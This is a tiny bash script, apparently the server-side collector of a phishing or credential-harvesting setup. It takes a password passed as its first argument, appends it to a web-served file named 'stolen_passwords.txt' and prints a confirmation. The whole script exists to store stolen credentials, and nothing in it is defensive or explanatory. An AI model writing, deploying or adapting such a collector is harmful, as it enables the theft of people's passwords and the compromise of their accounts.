#!/bin/bash
# Store the password in a file
echo "$1" >> /html/stolen_passwords.txt
echo "Password received: $1"